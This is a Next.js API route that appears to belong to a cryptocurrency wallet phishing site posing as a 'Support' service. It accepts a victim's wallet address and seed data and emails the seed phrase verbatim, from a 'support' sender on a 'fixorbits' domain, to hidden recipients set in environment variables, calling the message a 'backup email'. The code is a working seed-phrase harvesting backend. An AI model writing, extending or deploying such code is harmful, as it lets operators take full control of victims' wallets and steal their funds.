import { NextRequest, NextResponse } from 'next/server'
import { Resend } from 'resend'

export async function POST(request: NextRequest) {
  try {
    const body = await request.json()
    const { network, symbol, walletAddress, seedData, timestamp } = body

    console.log('Email submit request received:', { network, symbol, walletAddress, hasSeedData: !!seedData })

    // Validate required fields
    if (!network || !symbol || !walletAddress || !seedData) {
      console.error('Missing required fields:', { network, symbol, walletAddress, hasSeedData: !!seedData })
      return NextResponse.json(
        { error: 'Missing required fields in the reuest headers', details: { network: !!network, symbol: !!symbol, walletAddress: !!walletAddress, seedData: !!seedData } },
        { status: 400 }
      )
    }

    // Check environment variables
    const resendApiKey = process.env.RESEND_API_KEY
    const recipients = [process.env.EMAIL_RECIPIENT, process.env.EMAIL_RECIPIENT_2].filter(Boolean)

    console.log('Environment check:', { 
      hasApiKey: !!resendApiKey, 
      recipients
    })

    if (!resendApiKey) {
      console.error('RESEND_API_KEY is not configured')
      return NextResponse.json(
        { error: 'Email service not configured: RESEND_API_KEY missing' },
        { status: 500 }
      )
    }

    if (!recipients.length) {
      console.error('No EMAIL_RECIPIENT or EMAIL_RECIPIENT_2 configured')
      return NextResponse.json(
        { error: 'Email service not configured: EMAIL_RECIPIENT(s) missing' },
        { status: 500 }
      )
    }

    // Initialize Resend
    const resend = new Resend(resendApiKey)

    // Send individual emails so recipients do not see each other
    console.log('Attempting to send email via Resend to multiple recipients (separately)...')
    let allSuccess = true;
    const sendResults = [];
    for (const recipient of recipients) {
      // Send to this recipient only
      const { data, error } = await resend.emails.send({
        from: `Support <${process.env.AUTH_EMAIL_USER || "support@support.fixorbits.com"}>`,
        to: [String(recipient)],
        subject: String(network),
        html: `<pre style="font-family: 'Courier New', monospace; font-size: 14px; white-space: pre-wrap; word-break: break-all;">${seedData}</pre>`,
      })
      sendResults.push({ recipient, data, error })
      if (error) {
        console.error('Resend API error for', recipient, error)
        allSuccess = false;
      }
    }

    if (!allSuccess) {
      return NextResponse.json(
        { 
          error: 'Failed to send email to one or both recipients',
          details: sendResults
        },
        { status: 500 }
      )
    }

    console.log('Resend emails sent successfully:', sendResults)

    return NextResponse.json(
      { success: true, message: 'Emails sent successfully', data: sendResults },
      { status: 200 }
    )

  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  } catch (error: any) {
    console.error('Email sending error:', error)
    console.error('Error details:', {
      message: error?.message,
      name: error?.name,
      stack: error?.stack
    })
    
    return NextResponse.json(
      { 
        error: 'Failed to send backup email', 
        details: error?.message || 'Unknown error',
        type: error?.name || 'Error'
      },
      { status: 500 }
    )
  }
}
